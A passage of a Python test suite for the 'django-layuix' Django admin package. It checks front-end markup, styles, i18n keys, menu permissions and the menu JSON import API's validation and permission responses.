        self.assertIn('/static/layui/js/common.js', page)
        self.assertIn("LayuiUI.hasPerm('plugin:edit')", page)
        self.assertIn('LayuiUI.dialog', page)
        self.assertIn('response.status === 403', page)
        self.assertNotIn('window.alert', page)
        self.assertNotIn('window.confirm', page)
        self.assertNotIn('window.prompt', page)
        self.assertIn("'停用' : '启用'", page)
        self.assertIn("'插件已启用' : '插件已停用'", page)
        self.assertIn("action === 'enable'", page)
        self.assertIn("action === 'disable'", page)
        self.assertIn("@api_permission_required('plugin:view')\ndef plugin_manifest", views)

    def test_plugin_dependency_config_uses_raw_api_get(self):
        """插件配置读取必须走 raw=true，避免把配置对象误当数组解包。"""
        page = self._read(self.pages_dir / 'plugin-dependencies.html')
        self.assertIn('apiGet(configUrl, true)', page)
        self.assertNotIn('apiGet(configUrl).then', page)

    def test_server_open_log_page_passes_server_id(self):
        """日志分析入口必须把当前服务器 ID 带入 URL。"""
        server = self._read(self.pages_dir / 'server.html')
        self.assertIn('log-analysis.html?server_id=', server)
        self.assertIn('encodeURIComponent(serverData.id)', server)
        self.assertNotIn("var url = '/static/layui/pages/log-analysis.html';", server)

    def test_row_more_menu_supports_keyboard_navigation(self):
        """更多菜单支持方向键与 Home/End 移动焦点。"""
        common = self._read(self.js_dir / 'common.js')
        for key in ('ArrowDown', 'ArrowUp', 'Home', 'End'):
            self.assertIn(key, common)
        self.assertIn('items[next].focus()', common)

    def test_confirm_dialogs_use_admin_visual_language(self):
        """原生 layer.confirm 弹窗与后台统一弹窗视觉对齐。"""
        css = (self.root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        common_js = self._read(self.js_dir / 'common.js')
        oidc = self._read(self.pages_dir / 'oidc-settings.html')
        self.assertIn('.layui-layer.layui-layer-dialog .layui-layer-title', css)
        self.assertIn('.layui-layer.layui-layer-dialog .layui-layer-btn', css)
        self.assertIn('.layui-layer.layui-layer-dialog .layui-layer-btn .layui-layer-btn0', css)
        self.assertIn('border-radius: var(--radius-lg)', css)
        self.assertIn('border-radius: var(--radius-lg) var(--radius-lg) 0 0', css)
        self.assertIn('border-radius: 0 0 var(--radius-lg) var(--radius-lg)', css)
        self.assertIn('border-radius: var(--button-radius)', css)
        self.assertIn('.layui-layer-msg { border-radius: var(--radius-md); }', css)
        self.assertIn('.layui-laypage button,', css)
        self.assertIn('margin-bottom: -8px', css)
        self.assertIn('.layui-layer.layui-layer-admin form .menu-form-actions,', css)
        self.assertIn('background: #f8fafc', css)
        self.assertIn('overflowPx <= 24', common_js)
        self.assertIn("overflow: 'visible'", common_js)
        self.assertIn('function fitDialogDropdown', common_js)
        self.assertIn("dl.style.maxHeight = 'none'", common_js)
        self.assertIn('var naturalHeight = Math.max(dl.scrollHeight, dr.height)', common_js)
        self.assertIn('Math.min(naturalHeight, space, 360)', common_js)
        self.assertNotIn('max-height: 174px', css)
        self.assertIn('__layuiDialogDropdownFitBound', common_js)
        self.assertIn('min-width: 360px', css)
        self.assertIn('.layui-layer-dialog .layui-layer-content.layui-layer-padding', css)
        self.assertIn('.layui-layer-dialog .layui-layer-content .layui-layer-face', css)
        self.assertIn("layer.confirm(t('oidcSettings.confirmRotateText')", oidc)

    def test_policy_console_cards_and_status_placement(self):
        """权限治理三页卡片同行展示，状态提示贴近对应面板。"""
        abac = self._read(self.pages_dir / 'abac.html')
        constraints = self._read(self.pages_dir / 'constraints.html')
        scope = self._read(self.pages_dir / 'scope.html')
        css = (self.root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        i18n = self._read(self.js_dir / 'i18n.js')

        self.assertNotIn('class="pc-page-head"', abac)
        config_index = abac.index("t('abac.policyConfig')")
        count_index = abac.index('id="resourceCount"')
        form_index = abac.index('lay-filter="abacForm"')
        self.assertLess(config_index, count_index)
        self.assertLess(count_index, form_index)

        self.assertNotIn('class="pc-page-head"', constraints)
        self.assertNotIn('constraint.liveStatus', constraints)
        self.assertNotIn("'constraint.liveStatus'", i18n)
        self.assertIn("'abac.resourceCount': '可选资源 {0} 项'", i18n)

        self.assertNotIn('class="pc-page-head"', scope)
        tree_heading_index = scope.index("t('scope.tree')")
        count_index = scope.index('id="scopeNodeCount"')
        tree_index = scope.index('id="scopeTree"')
        self.assertLess(tree_heading_index, count_index)
        self.assertLess(count_index, tree_index)

        self.assertIn('.pc-panel-head-with-meta { display: flex;', css)
        self.assertIn(
            '.pc-summary, .pc-summary-three { grid-template-columns: repeat(2, minmax(0, 1fr)); }',
            css,
        )

    def test_dialog_refits_after_dynamic_content(self):
        """统一弹窗在动态内容渲染后重新测量高度并回到视口内。"""
        common = self._read(self.js_dir / 'common.js')
        self.assertIn('function fitLayer()', common)
        self.assertIn("layero.data('layuixFitLayer', fitLayer)", common)
        self.assertIn("var fitLayerFn = layero.data('layuixFitLayer')", common)
        self.assertIn('window.innerHeight - chromeHeight - 20', common)

    def test_i18n_keys_are_paired_and_used(self):
        """tenantSettings.* / batchTask.* 中英文键一一对应且全部被页面使用。"""
        i18n = self._read(self.js_dir / 'i18n.js')
        dictionaries = {'zh': set(), 'batch_zh': set(), 'en': set(), 'batch_en': set()}
        current = None
        key_pattern = re.compile(r"^\s*'((?:tenantSettings|batchTask)\.[^']+)'\s*:")
        for line in i18n.splitlines():
            stripped = line.strip()
            if stripped.startswith("'zh-hans': {"):
                current = 'zh'
                continue
            if stripped.startswith("'en': {"):
                current = 'en'
                continue
            match = key_pattern.match(line)
            if not current or not match:
                continue
            key = match.group(1)
            if current == 'zh':
                bucket = 'batch_zh' if key.startswith('batchTask.') else 'zh'
            else:
                bucket = 'batch_en' if key.startswith('batchTask.') else 'en'
            dictionaries[bucket].add(key)

        self.assertTrue(dictionaries['zh'])
        self.assertTrue(dictionaries['batch_zh'])
        self.assertEqual(dictionaries['zh'], dictionaries['en'])
        self.assertEqual(dictionaries['batch_zh'], dictionaries['batch_en'])

        expected_usage = {
            self.TENANT_PAGE: ('tenantSettings.', dictionaries['zh']),
            self.BATCH_PAGE: ('batchTask.', dictionaries['batch_zh']),
        }
        for filename, (prefix, defined) in expected_usage.items():
            page = self._read(self.pages_dir / filename)
            used = set(re.findall(r"\bt\(\s*'(" + re.escape(prefix) + r"[^']+)'", page))
            self.assertEqual(used, defined, '%s 的 i18n 键与页面使用不一致' % filename)

    def test_position_change_status_filter_uses_all_status_label(self):
        """调岗管理状态筛选默认项使用统一的“全部状态”文案。"""
        page = self._read(self.pages_dir / 'position-change.html')
        self.assertIn('<option value="">', page)
        self.assertIn("<option value=\"\">{{ t('data.allStatus') }}</option>", page)
        self.assertNotIn("{{ t('positionChange.all') }} {{ t('positionChange.status') }}", page)

    def test_position_job_level_options_render_as_html(self):
        """岗位弹窗职级选项必须作为 HTML 注入，不能被模板转义为文本。"""
        page = self._read(self.pages_dir / 'position.html')
        self.assertIn('{{- d.jobLevelOptions', page)
        self.assertNotIn('{{ d.jobLevelOptions', page)
        self.assertIn('name="job_level_id"', page)

    def test_region_parent_select_uses_remote_search(self):
        """地区弹窗上级选择应从接口按关键字检索，而不是只用本地缓存。"""
        page = self._read(self.pages_dir / 'region.html')
        common_js = self._read(self.js_dir / 'common.js')
        self.assertIn('data-remote-search-url="/admin/api/rbac/regions/', page)
        self.assertIn('data-exclude-prefix', page)
        self.assertIn('var loadRemoteOptions = function', common_js)
        self.assertIn("select.getAttribute('data-remote-search-url')", common_js)

    def test_dialog_selects_support_search_filter(self):
        """弹窗内的 Layui 下拉框统一支持输入过滤。"""
        common_js = self._read(self.js_dir / 'common.js')
        css = (self.root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('function enableDialogSelectSearch', common_js)
        self.assertIn("var input = box.querySelector('.layui-select-title input')", common_js)
        self.assertIn("input.removeAttribute('readonly')", common_js)
        self.assertIn('box.__layuiFilterActive', common_js)
        self.assertIn("input.addEventListener('blur', function()", common_js)
        self.assertIn("document.addEventListener('mousedown', function(event)", common_js)
        self.assertNotIn("className = 'layui-input layui-select-search'", common_js)
        self.assertIn('oldSearch.parentNode.removeChild(oldSearch)', common_js)
        self.assertIn("dl.style.overflowY = 'auto'", common_js)
        self.assertIn('overflow-y: auto !important', css)
        self.assertIn('overscroll-behavior: contain', css)
        self.assertIn('.layui-select-filter {', css)
        self.assertNotIn('.layui-select-search {', css)
        self.assertIn('.layui-select-empty', css)
        self.assertIn('页面下拉列表选项过多时自适应高度并滚动', css)
        self.assertIn('max-height: min(320px, 45vh);', css)

    def test_batch_task_dashboard_visualization(self):
        """概览保留状态分布与进度排行图表，任务列表使用卡片网格而非分组图表。"""
        page = self._read(self.pages_dir / 'batch-task.html')
        i18n = self._read(self.js_dir / 'i18n.js')
        for marker in (
            'echarts.min.js', 'batchMetrics', 'batchStatusChart',
            'batchProgressChart', 'batchCreateButton', 'id="batchFormTpl"',
            'function openTaskDialog', 'setOption', 'function statusColor',
            'data-edit-task', 'id="batchTableRows"',
            'batch-task-grid', 'batch-task-card', 'function renderTaskCard',
            'SUMMARY_URL', 'LayuiUI.getChartPalette', "window.addEventListener('themeChange'",
            'ResizeObserver', 'showLoading', 'var(--chart-height)'
        ):
            self.assertIn(marker, page)
        for marker in (
            '<table class="batch-table">', 'function renderTaskRow',
            'renderGroupCharts', 'batchGroupChart', 'class="batch-group-list"',
            '.batch-donut', '.batch-spinner'
        ):
            self.assertNotIn(marker, page)
        self.assertNotIn('id="batchForm" class="batch-form"', page)
        for key in (
            'batchTask.overviewTitle', 'batchTask.overviewHint',
            'batchTask.statusDistribution', 'batchTask.progressRanking',
            'batchTask.metricTotal', 'batchTask.metricRunning',
            'batchTask.metricSuccessRate', 'batchTask.metricAvgProgress',
            'batchTask.newTaskButton', 'batchTask.taskUnit'
        ):
            self.assertIn("'%s'" % key, i18n)

    def test_chart_palette_uses_resolved_theme_variables(self):
        common_js = self._read(self.js_dir / 'common.js')
        dashboard = self._read(self.pages_dir / 'dashboard.html')
        self.assertIn('function getChartPalette', common_js)
        self.assertIn('getPropertyValue(name)', common_js)
        self.assertIn('withAlpha: function(color, alpha)', common_js)
        self.assertIn('getChartPalette: getChartPalette', common_js)
        self.assertNotIn("color: 'var(--text-secondary)'", dashboard)
        self.assertNotIn("borderColor: 'var(--card-bg)'", dashboard)
        self.assertIn('ResizeObserver', dashboard)

    def test_role_inherited_checkbox_alignment(self):
        """继承角色复选框与文案使用 flex 对齐并收紧间距。"""
        page = self._read(self.pages_dir / 'role.html')
        self.assertIn('role-inherit-option', page)
        self.assertIn('display: inline-flex; align-items: center; gap: 6px', page)
        self.assertIn('.role-inherit-option input[type="checkbox"]', page)
        self.assertIn('lay-ignore', page)
        self.assertNotIn('display:inline-block;margin:0 14px 6px 0', page)

    def test_department_leader_uses_searchable_user_picker(self):
        """部门负责人从用户管理检索并回填联系方式。"""
        page = self._read(self.pages_dir / 'dept.html')
        js = self._read(self.js_dir / 'data-admin.js')
        css = (self.root / 'django_layuix/static/layui/css/data-admin.css').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('data-user-picker', page)
        self.assertIn("field: 'parent_name', title: t('data.parent')", page)
        self.assertRegex(page, r'data-admin\.js\?v=\d+\.\d+\.\d+')
        self.assertNotIn('data-admin.js?v=4', page)
        # 部门页历史沿用 css?v=6；升版至 3.1.62 后若统一缓存参数亦应通过。
        version = re.search(
            r"__version__\s*=\s*'([^']+)'",
            (self.root / 'django_layuix' / '__init__.py').read_text(encoding='utf-8'),
        ).group(1)
        self.assertTrue(
            'data-admin.css?v=6' in page or 'data-admin.css?v=%s' % version in page,
            page,
        )
        self.assertIn('DataAdmin.bindUserPicker', page)
        self.assertIn('function bindUserPicker', js)
        self.assertIn("setField(phoneName, user.phone)", js)
        self.assertIn("setField(emailName, user.email)", js)
        self.assertIn('.user-picker-list {', css)
        self.assertIn('max-height: 180px', css)

    def test_empty_default_table_toolbar_uses_full_width(self):
        """默认工具栏为空时，自定义工具栏不应为右侧工具保留空白。"""
        common = self._read(self.js_dir / 'common.js')
        css = (self.root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        dept = self._read(self.pages_dir / 'dept.html')
        region = self._read(self.pages_dir / 'region.html')
        self.assertIn('function syncTableToolbarSpacing(root)', common)
        self.assertIn('syncTableToolbarSpacing(document);', common)
        self.assertIn('syncTableToolbarSpacing: syncTableToolbarSpacing', common)
        self.assertIn(
            '.layui-table-view.layui-table-toolbar-no-default-tools .layui-table-tool-temp',
            css,
        )
        self.assertIn('padding-right: 0;', css)
        for page in (dept, region):
            self.assertNotIn('toolbar: DataAdmin.tableToolbar(', page)
            self.assertIn('class="data-toolbar-actions search-actions"', page)
        self.assertIn('data-toolbar-actions="departments"', dept)
        self.assertIn('data-toolbar-actions="regions"', region)
        self.assertIn('LayuiUI.stretchAllStandardTables();', region)

    def test_data_toolbar_buttons_are_text_only_and_short(self):
        """导入/导出/启用/停用/删除按钮统一为纯文案短标签。"""
        js = self._read(self.js_dir / 'data-admin.js')
        i18n = self._read(self.js_dir / 'i18n.js')
        user = self._read(self.pages_dir / 'user.html')
        start = js.find('function tableToolbar(resource)')
        end = js.find('function selectedIds(', start)
        toolbar = js[start:end]
        self.assertGreater(start, -1)
        self.assertGreater(end, start)
        for icon in (
            'layui-icon-upload', 'layui-icon-download-circle',
            'layui-icon-play', 'layui-icon-pause', 'layui-icon-delete',
        ):
            self.assertNotIn(icon, toolbar)
        for key, label in (
            ('data.batchEnable', '启用'),
            ('data.batchDisable', '停用'),
            ('data.batchDelete', '删除'),
            ('user.batchDelete', '删除'),
        ):
            self.assertIn("'%s': '%s'" % (key, label), i18n)
        for key, label in (
            ('data.batchEnable', 'Enable'),
            ('data.batchDisable', 'Disable'),
            ('data.batchDelete', 'Delete'),
            ('user.batchDelete', 'Delete'),
        ):
            self.assertIn("'%s': '%s'" % (key, label), i18n)
        self.assertNotIn(
            '<i class="layui-icon layui-icon-delete"></i> {{ t(\'user.batchDelete\') }}',
            user,
        )

    def test_single_cancel_dialog_closes_from_common_layer(self):
        """只读查看弹窗的单个取消按钮由公共 dialog 统一关闭。"""
        common = self._read(self.js_dir / 'common.js')
        role = self._read(self.pages_dir / 'role.html')
        self.assertIn("config.btn[0] === uiText('common.cancel', 'Cancel')", common)
        self.assertIn('config.yes = function(idx) { layer.close(idx); };', common)
        self.assertIn('function showRoleDetail(data)', role)
        self.assertIn("btn: [t('common.cancel')]", role)
        self.assertNotIn('standard: true', role[role.find('function showRoleDetail'):role.find('function showRoleDetail') + 1200])

    def test_dialog_height_refits_on_viewport_resize(self):
        """弹窗高度在视口变化时重新计算，不能停留在打开时的 max-height。"""
        common = self._read(self.js_dir / 'common.js')
        self.assertIn('function fitAllStandardDialogs()', common)
        self.assertIn("window.__layuiDialogFitBound = true", common)
        self.assertIn("window.__layuiDialogFitTimer = setTimeout(fitAllStandardDialogs, 100)", common)
        self.assertIn("$layer.data('layuixFitLayer')", common)
        self.assertIn('expandedHeight <= available', common)

    def test_user_position_start_date_roundtrip_ui(self):
        """用户任职生效日期需要回显到编辑弹窗并出现在列表。"""
        page = self._read(self.pages_dir / 'user.html')
        self.assertIn("position_start_date: userData.position_start_date || ''", page)
        self.assertIn("field: 'position_start_date'", page)

    def test_menu_and_dict_tables_use_responsive_heights(self):
        """菜单与字典表格按实际容器高度自适应。"""
        menu = self._read(self.pages_dir / 'menu.html')
        dictionary = self._read(self.pages_dir / 'dict.html')
        self.assertIn("var tableHeight = LayuiUI.containerTableHeight('.menu-table-scroll')", menu)
        self.assertNotIn('panelHeight = ', menu)
        self.assertIn('height: calc(100vh - 32px); min-height: 480px', dictionary)
        self.assertIn("height: LayuiUI.containerTableHeight('.dict-panel-left .dict-table-host')", dictionary)
        self.assertIn("height: LayuiUI.containerTableHeight('.dict-panel-right .dict-table-host')", dictionary)
        self.assertNotIn("'full-", dictionary)
        self.assertNotIn('dictHostHeight', dictionary)
        self.assertNotIn('syncDictTableHeights', dictionary)
        self.assertNotIn('resize.dictTables', dictionary)

    def test_recent_dialogs_do_not_leave_bottom_gap(self):
        """新增页面的表单弹窗使用自适应高度并填满内容区。"""
        css = (self.root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        plugin = self._read(self.pages_dir / 'plugin-dependencies.html')
        message = self._read(self.pages_dir / 'message.html')
        self.assertIn('.layui-layer.layui-layer-admin .layui-layer-resize { display: none; }', css)
        self.assertIn('.dialog-fill-content', css)
        self.assertIn('dialogHeight + ', plugin)
        self.assertNotIn("area: ['620px', '520px']", plugin)
        self.assertNotIn('height:360px', plugin)
        self.assertNotIn("'80%'", message)
        self.assertNotIn("'78%'", message)

    def test_native_layer_open_dialogs_use_admin_skin(self):
        """消息页原生弹窗也使用统一后台皮肤。"""
        message = self._read(self.pages_dir / 'message.html')
        self.assertGreaterEqual(message.count("skin: 'layui-layer-admin'"), 1)
        self.assertIn('message-layout', message)
        self.assertIn('message-panel-side', message)
        self.assertIn('message-panel-detail', message)

    def test_theme_editor_explains_usage_and_applies_globally(self):
        """主题编辑器提供使用说明，并在保存/重置后同步到父页面。"""
        page = self._read(self.pages_dir / 'theme-editor.html')
        i18n = self._read(self.js_dir / 'i18n.js')
        for key in (
            'themeEditor.variables', 'themeEditor.variablesHint',
            'themeEditor.steps', 'themeEditor.scopeHint', 'themeEditor.modeHint',
        ):
            self.assertIn('data-i18n="%s"' % key, page)
            self.assertGreaterEqual(i18n.count("'%s':" % key), 2)
        self.assertIn('function applyGlobalTheme(', page)
        self.assertIn('window.parent.applyCustomThemeVars(', page)
        self.assertGreaterEqual(page.count('applyGlobalTheme('), 3)
        self.assertNotIn('themeEditor.subtitle', page)
        self.assertNotIn('theme-editor-head', page)
        self.assertNotIn("'themeEditor.subtitle'", i18n)

        preview_index = page.index('data-i18n="themeEditor.preview"')
        actions_index = page.index('id="themeSaveBtn"')
        self.assertLess(preview_index, actions_index)
        self.assertIn('LayuiUI.dialog', page)
        self.assertNotIn('layer.open', page)
        self.assertIn('theme-export-dialog', page)

    def test_packaging_extras_follow_install_profiles(self):
        """安装形态与 pyproject extras 保持一致。"""
        try:
            import tomllib
        except ImportError:  # Python < 3.11，核心依赖提供 tomli
            import tomli as tomllib
        root = Path(__file__).resolve().parents[2]
        config = tomllib.loads((root / 'pyproject.toml').read_text(encoding='utf-8-sig'))
        project = config['project']
        self.assertIn('权限管理', project['description'])
        self.assertIn('组织人事', project['description'])
        self.assertIn('数据管理', project['description'])
        self.assertIn('Dashboard', project['description'])
        extras = project['optional-dependencies']
        self.assertTrue(any('paramiko' in item for item in extras['ops']))
        self.assertTrue(any('arq' in item for item in extras['ops']))
        self.assertTrue(any('channels' in item for item in extras['ops']))
        self.assertTrue(any('daphne' in item for item in extras['ops']))
        self.assertTrue(any('openai' in item for item in extras['ai']))
        self.assertEqual(sorted(extras['all']), sorted(extras['ops'] + extras['ai']))
        readme = self._read(root / 'README.md')
        self.assertIn('# 基础安装（包含权限管理 + 组织人事 + 数据管理 + Dashboard）', readme)
        self.assertIn('pip install django-layuix[ops]', readme)
        self.assertIn('pip install django-layuix[ai]', readme)

    def test_menu_grouping_final_structure(self):
        """菜单最终结构按确认的五大分组落库，且声明式菜单保持一致。"""
        from django_layuix.rbac.menu_declarative import load_declarative_menus
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/rbac/management/commands/init_menu.py').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('def _ensure_menu_grouping_v2', source)
        self.assertLess(
            source.index('register_page_permissions()'),
            source.index('self._ensure_menu_grouping_v2(force=force)'),
        )
        for marker in (
            "('操作日志', '运维管理', 3",
            "('消息推送', '系统管理', 4",
            "('插件依赖', '系统管理', 5",
            "('批量任务', '数据管理', 4",
            "('访问令牌', '权限管理', 9",
            "('租户管理', '权限管理', 10",
            "('OIDC 管理', '权限管理', 11",
            "('OAuth2 管理', '权限管理', 12",
        ):
            self.assertIn(marker, source)
        from .menu_permissions import MENU_VIEW_PERMISSIONS
        self.assertEqual(MENU_VIEW_PERMISSIONS['个人中心'], 'profile:view')
        data = load_declarative_menus(root / 'example/menus.json')
        menus = {item[0]: item for item in data['menus']}
        self.assertEqual(menus['操作日志'][5], '运维管理')
        self.assertEqual(menus['消息推送'][5], '系统管理')
        self.assertEqual(menus['插件依赖'][5], '系统管理')
        self.assertEqual(menus['批量任务'][5], '数据管理')
        self.assertEqual(menus['访问令牌'][5], '权限管理')
        self.assertEqual(menus['租户管理'][5], '权限管理')

    def test_menu_permission_codes_are_enforced(self):
        """菜单权限码已进入菜单映射与强制校验集合。"""
        from .menu_permissions import MENU_VIEW_PERMISSIONS
        from .permission_registry import ENFORCED_PERMISSION_CODES

        self.assertEqual(MENU_VIEW_PERMISSIONS['租户管理'], 'tenant:manage')
        self.assertEqual(MENU_VIEW_PERMISSIONS['批量任务'], 'batch:view')
        self.assertIn('tenant:manage', ENFORCED_PERMISSION_CODES)
        self.assertIn('batch:view', ENFORCED_PERMISSION_CODES)


class MenuImportTests(TestCase):
    """菜单 JSON 导入：预览、权限、幂等注册与前端契约。"""

    PREVIEW_URL = '/admin/api/rbac/menus/import/preview/'
    IMPORT_URL = '/admin/api/rbac/menus/import/'
    DECLARATION = {
        'menus': [{
            'name': '导入目录', 'icon': 'layui-icon-app', 'menu_type': 1, 'sort': 10,
            'children': [{
                'name': '导入页面', 'path': '/static/demo/pages/import.html',
                'menu_type': 2, 'sort': 1,
            }],
        }],
        'buttons': [{
            'name': '导入新增', 'parent': '导入页面',
            'permission': 'demo:import', 'sort': 1,
        }],
    }

    def setUp(self):
        User = get_user_model()
        self.admin = User.objects.create_superuser(
            username='menu_import_admin', email='import@example.com',
            password='pass12345',
        )
        self.viewer = User.objects.create_user(
            username='menu_import_viewer', password='pass12345',
        )
        # 示例项目 AppConfig 会预置内置菜单，统计时使用初始数量作为基线。
        self.initial_menu_count = Menu.objects.count()
        force_login_with_token(self.client, self.admin)

    def _content(self, declaration=None):
        """生成待导入的 JSON 文本。"""
        import json

        return json.dumps(
            self.DECLARATION if declaration is None else declaration,
            ensure_ascii=False,
        )

    def test_unauthorized_user_cannot_preview_or_import(self):
        """未获得 menu:edit 的登录用户访问两个接口均返回 403。"""
        client = Client()
        force_login_with_token(client, self.viewer)
        payload = {'content': self._content()}
        for url in (self.PREVIEW_URL, self.IMPORT_URL):
            with self.subTest(url=url):
                response = client.post(url, payload, content_type='application/json')
                self.assertEqual(response.status_code, 403)
                self.assertEqual(response.json()['code'], 403)
        self.assertEqual(Menu.objects.count(), self.initial_menu_count)

    def test_preview_json_text_does_not_write(self):
        """JSON 文本预览返回数量与树摘要，且不写数据库。"""
        response = self.client.post(
            self.PREVIEW_URL,
            {'content': self._content()},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        payload = response.json()
        self.assertEqual(payload['code'], 200)
        data = payload['data']
        self.assertEqual(data['menu_count'], 2)
        self.assertEqual(data['button_count'], 1)
        self.assertEqual(data['menus'][0][0], '导入目录')
        self.assertEqual(data['buttons'][0][2], 'demo:import')
        self.assertEqual(len(data['tree']), 1)
        root = data['tree'][0]
        self.assertEqual(root['name'], '导入目录')
        self.assertEqual(root['children'][0]['name'], '导入页面')
        self.assertEqual(
            root['children'][0]['buttons'][0]['permission'], 'demo:import'
        )
        self.assertEqual(data['unmatched_buttons'], [])
        self.assertEqual(Menu.objects.count(), self.initial_menu_count)

    def test_preview_multipart_upload_and_reject_non_json(self):
        """multipart 上传 .json 可预览，上传非 .json 返回 400。"""
        from django.core.files.uploadedfile import SimpleUploadedFile

        upload = SimpleUploadedFile(
            'menus.json', self._content().encode('utf-8'),
            content_type='application/json',
        )
        response = self.client.post(self.PREVIEW_URL, {'file': upload})
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['data']['menu_count'], 2)

        invalid = SimpleUploadedFile('menus.yaml', b'menus: []\n', content_type='text/yaml')
        response = self.client.post(self.PREVIEW_URL, {'file': invalid})
        self.assertEqual(response.status_code, 400)
        self.assertIn('仅支持 .json', response.json()['msg'])
        self.assertEqual(Menu.objects.count(), self.initial_menu_count)

    def test_import_accepts_multipart_file(self):
        """导入接口同样接受 multipart .json 文件字段。"""
        from django.core.files.uploadedfile import SimpleUploadedFile

        upload = SimpleUploadedFile(
            'menus.json', self._content().encode('utf-8'),
            content_type='application/json',
        )
        response = self.client.post(self.IMPORT_URL, {'file': upload})
        self.assertEqual(response.status_code, 200)
        data = response.json()['data']
        self.assertEqual(data['created_menus'], 2)
        self.assertEqual(data['created_buttons'], 1)
        self.assertEqual(Menu.objects.count(), self.initial_menu_count + 3)

    def test_import_creates_menus_and_buttons(self):
        """导入创建菜单和按钮，并返回 created/skipped 统计。"""
        response = self.client.post(
            self.IMPORT_URL,
            {'content': self._content()},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        data = response.json()['data']
        self.assertEqual(data['created_menus'], 2)
        self.assertEqual(data['skipped_menus'], 0)
        self.assertEqual(data['created_buttons'], 1)
        self.assertEqual(data['skipped_buttons'], 0)
        self.assertEqual(data['menu_count'], 2)
        self.assertEqual(data['button_count'], 1)
        self.assertTrue(
            {'导入目录', '导入页面', '导入新增'}.issubset(
                set(Menu.objects.values_list('name', flat=True))
            )
        )
        self.assertEqual(Menu.objects.count(), self.initial_menu_count + 3)
        button = Menu.objects.get(name='导入新增')
        parent = Menu.objects.get(name='导入页面')
        self.assertEqual(button.parent_id, parent.pk)
        self.assertEqual(button.menu_type, 3)
        self.assertEqual(button.permission, 'demo:import')

    def test_repeated_import_skips_existing(self):
        """重复导入遵循 skip_existing，不再创建或覆盖已有项。"""
        payload = {'content': self._content()}
        self.assertEqual(
            self.client.post(self.IMPORT_URL, payload, content_type='application/json').status_code,
            200,
        )
        response = self.client.post(self.IMPORT_URL, payload, content_type='application/json')
        self.assertEqual(response.status_code, 200)
        data = response.json()['data']
        self.assertEqual(data['created_menus'], 0)
        self.assertEqual(data['skipped_menus'], 2)
        self.assertEqual(data['created_buttons'], 0)
        self.assertEqual(data['skipped_buttons'], 1)
        self.assertEqual(Menu.objects.count(), self.initial_menu_count + 3)

    def test_invalid_json_duplicate_names_and_cycles_return_400(self):
        """非法 JSON、重复名称与父子循环在两个接口均返回 400。"""
        cases = [
            ('{', 'JSON'),
            (self._content({
                'menus': [{'name': '重复菜单'}, {'name': '重复菜单'}],
                'buttons': [],
            }), '重复'),
            (self._content({
                'menus': [
                    {'name': '循环甲', 'parent': '循环乙'},
                    {'name': '循环乙', 'parent': '循环甲'},
                ],
                'buttons': [],
            }), '循环'),
        ]
        for url in (self.PREVIEW_URL, self.IMPORT_URL):
            for content, fragment in cases:
                with self.subTest(url=url, fragment=fragment):
                    response = self.client.post(
                        url, {'content': content}, content_type='application/json'
                    )
                    self.assertEqual(response.status_code, 400)
                    self.assertIn(fragment, response.json()['msg'])
        self.assertEqual(Menu.objects.count(), self.initial_menu_count)

    def test_page_dom_ids_and_import_i18n_keys_are_complete(self):
        """导入弹窗关键 DOM 齐全，menu.import* 中英键配对且全部使用。"""
        root = Path(__file__).resolve().parents[2]
        page = (root / 'django_layuix/static/layui/pages/menu.html').read_text(
            encoding='utf-8-sig'
        )
        i18n = (root / 'django_layuix/static/layui/js/i18n.js').read_text(
            encoding='utf-8-sig'
        )
        for dom_id in (
            'menuImportBtn', 'menuImportFile', 'menuImportText', 'menuImportTemplateBtn',
            'menuImportPreviewBtn', 'menuImportConfirmBtn', 'menuImportCancelBtn',
            'menuImportPreview', 'menuImportError', 'menuImportStatus',
            'menuTableScroll',
        ):
            self.assertIn('id="%s"' % dom_id, page)
        actions_index = page.index('id="menuImportPreviewBtn"')
        for dom_id in ('menuImportStatus', 'menuImportError', 'menuImportPreview'):
            self.assertLess(page.index('id="%s"' % dom_id), actions_index)
        for marker in (
            'accept=".json,application/json"', 'new FileReader()',
            'URL.createObjectURL', 'menu-import-template.json',
            '/admin/api/rbac/menus/import/preview/',
            '/admin/api/rbac/menus/import/',
            "LayuiUI.hasPerm('menu:edit')", 'role="alert"',
            'aria-live="polite"', ':focus-visible',
            '.menu-import-status:empty, .menu-import-error:empty',
            '@media (max-width: 720px)', 'overflow-x: auto',
        ):
            self.assertIn(marker, page)
        self.assertNotIn('window.alert', page)
        self.assertNotIn("t('menu.import' +", page)

        dictionaries = {'zh': set(), 'en': set()}
        current = None
        key_pattern = re.compile(r"^\s*'(menu\.import\.[^']+)'\s*:")
        for line in i18n.splitlines():
            stripped = line.strip()
            if stripped.startswith("'zh-hans': {"):
                current = 'zh'
                continue
            if stripped.startswith("'en': {"):
                current = 'en'
                continue
            match = key_pattern.match(line)
            if current and match:
                dictionaries[current].add(match.group(1))
        self.assertTrue(dictionaries['zh'])
        self.assertEqual(dictionaries['zh'], dictionaries['en'])
        used = set(re.findall(r"\bt\(\s*'(menu\.import\.[^']+)'", page))
        self.assertEqual(used, dictionaries['zh'])

    def test_declarative_content_api_is_json_only(self):
        """文本内容解析/注册函数接受 JSON 文本，仍拒绝 YAML 路径与非法字节。"""
        import tempfile
        from pathlib import Path

        from .menu_declarative import (
            load_declarative_menus, parse_declarative_menus_content,
            register_declarative_menus_content,
        )

        text = self._content()
        content = text.encode('utf-8')
        self.assertEqual(
            parse_declarative_menus_content(content),
            parse_declarative_menus_content(text),
        )
        with self.assertRaises(ValueError):
            parse_declarative_menus_content('menus: []')
        with self.assertRaises(ValueError):
            parse_declarative_menus_content(b'\xff\xfe')

        register_declarative_menus_content(content, skip_existing=True)
        register_declarative_menus_content(content, skip_existing=True)
        self.assertEqual(Menu.objects.count(), self.initial_menu_count + 3)

        with tempfile.TemporaryDirectory() as tmp_dir:
